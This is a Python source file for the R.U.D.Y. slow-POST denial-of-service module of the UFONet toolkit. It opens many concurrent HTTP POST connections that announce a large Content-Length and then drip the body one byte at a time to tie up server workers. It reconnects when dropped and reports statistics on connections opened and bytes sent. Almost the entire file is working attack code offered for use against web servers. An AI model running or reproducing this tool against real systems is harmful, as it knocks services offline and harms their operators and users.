#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Native R.U.D.Y. slow-POST module for UFONet.

This is a self-contained native implementation of the R.U.D.Y. slow-POST
technique.  It has no external binary, bridge, or framework dependency.

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

This file is part of UFONet and is distributed under the GNU General Public
License version 3 or later.
"""
from __future__ import annotations

import socket
import threading
from typing import Optional

from core.mods._http_attack import (
    AttackError,
    AttackStats,
    DEFAULT_CONNECT_TIMEOUT,
    MAX_CONCURRENCY,
    MAX_DURATION,
    ResolvedTarget,
    SocketRegistry,
    bounded_float,
    bounded_int,
    close_socket,
    connect_resolved,
    effective_concurrency,
    format_rate,
    load_user_agents,
    make_tls_context,
    parse_target,
    resolve_target,
    run_bounded_workers,
)

CONTENT_TYPE = "application/x-www-form-urlencoded"
DRIP_BYTES = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
MAX_CONTENT_LENGTH = 16 * 1024 * 1024


class RUDYSLOW(object):
    """Open POST requests with a large Content-Length and drip the body."""

    def __init__(
        self,
        concurrency: int = 32,
        timeout: float = DEFAULT_CONNECT_TIMEOUT,
        content_length: int = 100000,
        byte_interval: float = 1.0,
        strict_tls: bool = True,
        allow_private: bool = False,
    ) -> None:
        self.concurrency = effective_concurrency(
            bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY)
        )
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        self.content_length = bounded_int(
            content_length,
            "content length",
            1,
            MAX_CONTENT_LENGTH,
        )
        self.byte_interval = bounded_float(
            byte_interval,
            "byte interval",
            0.1,
            3600.0,
        )
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)
        self.user_agents = load_user_agents()

    def _worker(
        self,
        worker_id: int,
        stop_event: threading.Event,
        stats: AttackStats,
        resolved: ResolvedTarget,
        socket_registry: SocketRegistry,
    ) -> None:
        tls_context = (
            make_tls_context(self.strict_tls)
            if resolved.target.use_ssl
            else None
        )
        ua = self.user_agents[worker_id % len(self.user_agents)]

        while not stop_event.is_set():
            sock: Optional[socket.socket] = None
            active = False
            try:
                sock = connect_resolved(
                    resolved,
                    timeout=self.timeout,
                    tls_context=tls_context,
                )
                socket_registry.register(sock)
                headers = (
                    "POST %s HTTP/1.1\r\n"
                    "Host: %s\r\n"
                    "User-Agent: %s\r\n"
                    "Content-Type: %s\r\n"
                    "Content-Length: %d\r\n"
                    "Connection: keep-alive\r\n"
                    "\r\n"
                    % (
                        resolved.target.path,
                        resolved.target.authority,
                        ua,
                        CONTENT_TYPE,
                        self.content_length,
                    )
                )
                sock.sendall(headers.encode("ascii", errors="ignore"))
                stats.increment("opened")
                stats.increment("active")
                active = True

                sent = 0
                while sent < self.content_length and not stop_event.is_set():
                    if stop_event.wait(self.byte_interval):
                        break
                    sock.sendall(DRIP_BYTES[sent % len(DRIP_BYTES):sent % len(DRIP_BYTES) + 1])
                    sent += 1
                    stats.increment("bytes")
            except Exception:
                stats.increment("errors")
            finally:
                if active:
                    stats.increment("active", -1)
                stats.increment("dropped")
                socket_registry.unregister(sock)
                close_socket(sock)
                if not stop_event.is_set():
                    stats.increment("reconnects")
                    stop_event.wait(0.05)

    def attacking(self, target: str, duration: int) -> bool:
        """Run the slow-POST attack for a bounded duration."""
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        parsed = parse_target(target)
        resolved = resolve_target(parsed, allow_private=self.allow_private)

        print(
            "[Info] [AI] [RUDYSLOW] Ready: %s://%s%s (%ds, %d connections)"
            % (
                parsed.scheme,
                parsed.authority,
                parsed.path,
                run_seconds,
                self.concurrency,
            )
        )

        socket_registry = SocketRegistry()

        def worker(
            worker_id: int,
            stop_event: threading.Event,
            stats: AttackStats,
        ) -> None:
            self._worker(worker_id, stop_event, stats, resolved, socket_registry)

        stats, elapsed = run_bounded_workers(
            worker,
            self.concurrency,
            run_seconds,
            name="UFONet-RUDYSLOW",
            socket_registry=socket_registry,
        )
        snapshot = stats.snapshot()
        opened = snapshot.get("opened", 0)
        dripped = snapshot.get("bytes", 0)
        reconnects = snapshot.get("reconnects", 0)
        print(
            "[Info] [AI] [RUDYSLOW] Complete: opened=%d bytes=%d "
            "reconnects=%d rate=%.0f B/s"
            % (opened, dripped, reconnects, format_rate(dripped, elapsed))
        )
        return True


__all__ = ["RUDYSLOW"]
